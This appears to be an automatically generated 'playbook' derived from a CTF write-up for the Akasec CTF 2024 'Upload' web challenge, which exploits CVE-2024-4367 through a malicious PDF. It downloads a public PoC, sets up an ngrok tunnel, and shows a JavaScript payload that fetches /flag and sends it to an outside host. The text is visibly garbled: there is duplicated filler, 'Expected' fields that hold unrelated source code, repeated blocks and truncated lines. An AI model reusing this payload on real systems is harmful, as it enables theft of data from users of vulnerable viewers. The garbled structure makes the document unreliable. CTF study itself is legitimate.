# Upload

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-78A47F562BF69F42`
> Repository: siunam321/CTF-Writeups
> Original path: Akasec-CTF-2024/Web/Upload/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Akasec-CTF-2024/Web/Upload/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Akasec CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 158 solves / 100 points Author: @S0nG0ku Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 158 solves / 100 points Author: @S0nG0ku Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Upload and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation
- Exploitation (command 2)

## Tools

burpsuite, wget, python, file

## Phases

### enumeration: Enumeration

Index page: Hmm... It seems empty in here. Let's try to create a new account via the "Signup" page: Upon signing up a new account, it redirected us to the "Login" page: After logging in, we'll met with the upload page: Uh... Let's try to upload a file for testing: Hmm... It only accepts .pdf format... Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /upload with form data parameter file. Now, let's try to upload a sample PDF file and see what will happen

```bash
┌[siunam♥Mercury]-(~/Downloads)-[2024.06.10|13:01:16(HKT)]
└> echo -n 'test' > test.txt
```

**Expected:** const express = require('express');
[...]
const app = express();
[...]
app.get('/flag', (req, res) => {
  let ip = req.connection.remoteAddress;
  if (ip === '127.0.0.1') {
    res.json({ flag: '<REDACTED_FLAG>' });
  } else {
    res.status(403).json({ error: 'Access denied' });
  }
});
[...]
...
[...]
const bot = require("./bot")
[...]
app.post("/report", limit, async (req, res) => {
    const { url } = req.body;
    if (!url) {
        return res.status(400).send({ error: "Url is missing." });
    }
    if (!RegExp(bot.urlRegex).test(url)) {
        return res.status(422).send({ error: "URL din't match this regex format " + bot.urlRegex })
    }
    if (await bot.bot(url)) {
        return res.send({ success: "Admin successfully visited the URL." });
    } else {
        return res.status(500).send({ error: "Admin failed to visit the URL." });
    }
});
[...]
...
const puppeteer = require('puppeteer');

const CONFIG = {
    [...]
    APPURL: process.env['APPURL'] || "http://127.0.0.1:5000",
    [...]
}
[...]
const initBrowser = puppeteer.launch({
    executablePath: "/usr/bin/chromium-browser",
    headless: true,
    [...]
});
[...]
module.exports = {
    [...]
    urlRegex:

### enumeration: Enumeration (command 2)

Index page: Hmm... It seems empty in here. Let's try to create a new account via the "Signup" page: Upon signing up a new account, it redirected us to the "Login" page: After logging in, we'll met with the upload page: Uh... Let's try to upload a file for testing: Hmm... It only accepts .pdf format... Burp Suite HTTP history: When we clicked the "Upload" button, it'll send a POST request to /upload with form data parameter file. Now, let's try to upload a sample PDF file and see what will happen

```bash
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:08:26(HKT)]
└> file upload.zip
upload.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:08:26(HKT)]
└> unzip upload.zip
Archive:  upload.zip
   creating: upload/
  inflating: upload/app.js
  inflating: upload/bot.js
  inflating: upload/Dockerfile
   creating: upload/img/
 extracting: upload/img/img.jpg
  inflating: upload/package-lock.json
  inflating: upload/package.json
   creating: upload/views/
  inflating: upload/views/bot.ejs
  inflating: upload/views/index.ejs
  inflating: upload/views/login.ejs
  inflating: upload/views/signup.ejs
  inflating: upload/views/upload.ejs
  inflating: upload/views/view.ejs
```

**Expected:** const express = require('express');
[...]
const app = express();
[...]
app.get('/flag', (req, res) => {
  let ip = req.connection.remoteAddress;
  if (ip === '127.0.0.1') {
    res.json({ flag: '<REDACTED_FLAG>' });
  } else {
    res.status(403).json({ error: 'Access denied' });
  }
});
[...]
...
[...]
const bot = require("./bot")
[...]
app.post("/report", limit, async (req, res) => {
    const { url } = req.body;
    if (!url) {
        return res.status(400).send({ error: "Url is missing." });
    }
    if (!RegExp(bot.urlRegex).test(url)) {
        return res.status(422).send({ error: "URL din't match this regex format " + bot.urlRegex })
    }
    if (await bot.bot(url)) {
        return res.send({ success: "Admin successfully visited the URL." });
    } else {
        return res.status(500).send({ error: "Admin failed to visit the URL." });
    }
});
[...]
...
const puppeteer = require('puppeteer');

const CONFIG = {
    [...]
    APPURL: process.env['APPURL'] || "http://127.0.0.1:5000",
    [...]
}
[...]
const initBrowser = puppeteer.launch({
    executablePath: "/usr/bin/chromium-browser",
    headless: true,
    [...]
});
[...]
module.exports = {
    [...]
    urlRegex:

### exploitation: Exploitation

Let's search for public exploit, like PoC (Proof-of-Concept)! By Googling the CVE ID, we can find this PoC: Let's download the PoC Python script! In that GitHub repository, the PoC usage is like this: Let's try to popup an alert box! Then upload it: Nice! We can confirm that this web application is vulnerable to CVE-2024-4367! Now, let's host a web server to receive the exfiltrated flag! To do so, I'll be using Python's http.server: Then, I'll use Ngrok to do port forwarding: Note: The Access-Co

```bash
python3 CVE-2024-4367.py "alert(document.domain)"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:42:30(HKT)]
└> wget https://raw.githubusercontent.com/LOURC0D3/CVE-2024-4367-PoC/main/CVE-2024-4367.py
[...]
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:47(HKT)]
└> python3 CVE-2024-4367.py "alert(document.domain)"
[+] Created malicious PDF file: poc.pdf
[+] Open the file with the vulnerable application to trigger the exploit.
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:54(HKT)]
└> file poc.pdf          
poc.pdf: PDF document, version 1.4, 1 page(s)
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web)-[2024.06.10|14:16:56(HKT)]
└> ngrok http 80 --response-header-add="Access-Control-Allow-Origin:*"
[...]
Forwarding                    https://fa9e-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:51:51(HKT)]
└> python3 CVE-2024-4367.py 'fetch("/flag")
  .then(response => response.json())
  .then(data => {
    const flag = encodeURIComponent(JSON.stringify(data));
    return fetch(`https://fa9e-{REDACTED}.ngrok-free.app/?flag=${flag}`);
  })'
[+] Created malicious PDF file: po

### exploitation: Exploitation (command 2)

Let's search for public exploit, like PoC (Proof-of-Concept)! By Googling the CVE ID, we can find this PoC: Let's download the PoC Python script! In that GitHub repository, the PoC usage is like this: Let's try to popup an alert box! Then upload it: Nice! We can confirm that this web application is vulnerable to CVE-2024-4367! Now, let's host a web server to receive the exfiltrated flag! To do so, I'll be using Python's http.server: Then, I'll use Ngrok to do port forwarding: Note: The Access-Co

```bash
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|14:16:11(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:42:30(HKT)]
└> wget https://raw.githubusercontent.com/LOURC0D3/CVE-2024-4367-PoC/main/CVE-2024-4367.py
[...]
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:47(HKT)]
└> python3 CVE-2024-4367.py "alert(document.domain)"
[+] Created malicious PDF file: poc.pdf
[+] Open the file with the vulnerable application to trigger the exploit.
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:54(HKT)]
└> file poc.pdf          
poc.pdf: PDF document, version 1.4, 1 page(s)
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web)-[2024.06.10|14:16:56(HKT)]
└> ngrok http 80 --response-header-add="Access-Control-Allow-Origin:*"
[...]
Forwarding                    https://fa9e-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:51:51(HKT)]
└> python3 CVE-2024-4367.py 'fetch("/flag")
  .then(response => response.json())
  .then(data => {
    const flag = encodeURIComponent(JSON.stringify(data));
    return fetch(`https://fa9e-{REDACTED}.ngrok-free.app/?flag=${flag}`);
  })'
[+] Created malicious PDF file: po

### exploitation: Exploitation (command 3)

Let's search for public exploit, like PoC (Proof-of-Concept)! By Googling the CVE ID, we can find this PoC: Let's download the PoC Python script! In that GitHub repository, the PoC usage is like this: Let's try to popup an alert box! Then upload it: Nice! We can confirm that this web application is vulnerable to CVE-2024-4367! Now, let's host a web server to receive the exfiltrated flag! To do so, I'll be using Python's http.server: Then, I'll use Ngrok to do port forwarding: Note: The Access-Co

```javascript
fetch("/flag")
  .then(response => response.json())
  .then(data => {
    const flag = encodeURIComponent(JSON.stringify(data));
    return fetch(`?flag=${flag}`);
  })
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:42:30(HKT)]
└> wget https://raw.githubusercontent.com/LOURC0D3/CVE-2024-4367-PoC/main/CVE-2024-4367.py
[...]
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:47(HKT)]
└> python3 CVE-2024-4367.py "alert(document.domain)"
[+] Created malicious PDF file: poc.pdf
[+] Open the file with the vulnerable application to trigger the exploit.
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:43:54(HKT)]
└> file poc.pdf          
poc.pdf: PDF document, version 1.4, 1 page(s)
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web)-[2024.06.10|14:16:56(HKT)]
└> ngrok http 80 --response-header-add="Access-Control-Allow-Origin:*"
[...]
Forwarding                    https://fa9e-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
┌[siunam♥Mercury]-(~/ctf/Akasec-CTF-2024/Web/Upload)-[2024.06.10|13:51:51(HKT)]
└> python3 CVE-2024-4367.py 'fetch("/flag")
  .then(response => response.json())
  .then(data => {
    const flag = encodeURIComponent(JSON.stringify(data));
    return fetch(`https://fa9e-{REDACTED}.ngrok-free.app/?flag=${flag}`);
  })'
[+] Created malicious PDF file: po

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Akasec-CTF-2024/Web/Upload/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Akasec-CTF-2024/Web/Upload/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
